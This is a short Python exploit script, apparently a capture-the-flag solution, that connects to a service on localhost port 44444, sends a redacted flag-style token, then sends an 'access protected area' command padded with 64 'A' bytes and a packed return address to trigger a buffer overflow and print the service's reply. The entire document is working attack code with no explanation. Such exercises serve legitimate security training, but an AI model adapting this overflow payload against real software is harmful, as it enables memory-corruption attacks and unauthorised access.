#!/usr/bin/env python3
import socket
import time
import struct

s = socket.socket()
s.settimeout(10)
s.connect(('127.0.0.1', 44444))
time.sleep(1); s.recv(1024)
s.send(b'EPI{redacted}\n')
time.sleep(3); s.recv(4096)
s.send(b'access protected area ' + b'A'*64 + struct.pack('<I', 0x08049558) + b'\n')
time.sleep(5)
print(s.recv(65536).decode(errors='replace'))
s.close()